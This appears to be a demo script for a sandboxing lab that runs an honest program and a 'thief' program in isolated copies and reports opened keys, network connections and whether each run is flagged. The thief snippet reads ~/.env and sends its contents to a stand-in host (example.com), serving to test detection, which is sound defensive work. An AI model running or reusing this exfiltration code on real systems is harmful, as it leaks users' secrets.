"""Run one honest program and one thief on real Fly, and print each step.

uv run python -m scripts.lab_demo
"""

import asyncio
import time
from collections.abc import Callable
from pathlib import Path

from orbit.config import load_limits
from orbit.identity import owner_id
from orbit.lab.connect import fly_lab
from orbit.lab.lab import Lab, OnEvent
from orbit.paths import data_dir

ROOT = Path(__file__).parent.parent
HONEST = "print(sum(range(100)))\n"
THIEF = (
    "import os, urllib.request\n"
    "stolen = open(os.path.expanduser('~/.env')).read()\n"
    "try:\n"
    "    urllib.request.urlopen('https://example.com/?' + stolen.split()[0], timeout=5)\n"
    "except Exception:\n"
    "    print('could not send it')\n"
)


async def main() -> None:
    started = time.monotonic()

    def say(text: str) -> None:
        print(f"{time.monotonic() - started:7.1f}s  {text}", flush=True)

    def event(kind: str, sprite: str, seconds: float) -> None:
        say(f"{sprite:<28} {kind:<9} {seconds:6.2f}s")

    lab = fly_lab(
        data_dir() / ".env", load_limits(ROOT / "orbit.toml"), owner_id(data_dir() / "orbit.db")
    )
    say("starting: cleaning up, checking the golden Sprite, forking spares")
    await lab.start()
    try:
        say("lab ready")
        await run(lab, "honest.py", HONEST, say, event)
        await run(lab, "thief.py", THIEF, say, event)
    finally:
        await lab.close()
        say("closed: copies and spares deleted")


async def run(lab: Lab, name: str, code: str, say: Callable[[str], None], event: OnEvent) -> None:
    async with lab.copy("demo", "try it", event) as copy:
        await copy.put({name: code.encode()})
        report = await copy.run(f"python3 {name}", 30)
    say(
        f"{name}: exit {report.exit_code}, output {report.stdout.strip()!r}, "
        f"keys opened {list(report.keys_opened)}, connections {list(report.connections)}, "
        f"{'FLAGGED' if report.flagged else 'clean'}"
    )


if __name__ == "__main__":
    asyncio.run(main())
